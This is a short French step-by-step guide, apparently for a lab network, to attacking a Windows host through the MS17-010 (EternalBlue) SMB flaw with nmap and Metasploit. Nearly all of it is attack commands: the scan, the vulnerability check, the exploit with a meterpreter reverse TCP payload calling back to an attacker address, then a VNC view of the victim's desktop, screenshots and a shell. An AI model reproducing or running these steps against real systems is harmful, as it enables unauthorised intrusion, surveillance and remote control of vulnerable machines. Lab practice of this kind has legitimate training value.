# Guide complet - Pas à pas

## Étape 1 : Reconnaissance

nmap -PA 192.168.56.105
nmap -p445 --script smb-vuln-ms17-010

## Étape 2 : Lancer Metasploit

msfconsole


## Étape 3 : Vérifier la vulnérabilité
msf
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS 192.168.56.105
run


## Étape 4 : Charger l'exploit
msf
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.56.105
set LHOST 192.168.56.101
set LPORT 4444
set PAYLOAD windows/meterpreter/reverse_tcp


## Étape 5 : Lancer l'attaque
msf
run


## Étape 6 : Voir le bureau
msf
meterpreter > run vnc


## Étape 7 : Commandes utiles
msf
meterpreter > sysinfo
meterpreter > screenshot
meterpreter > shell
meterpreter > background
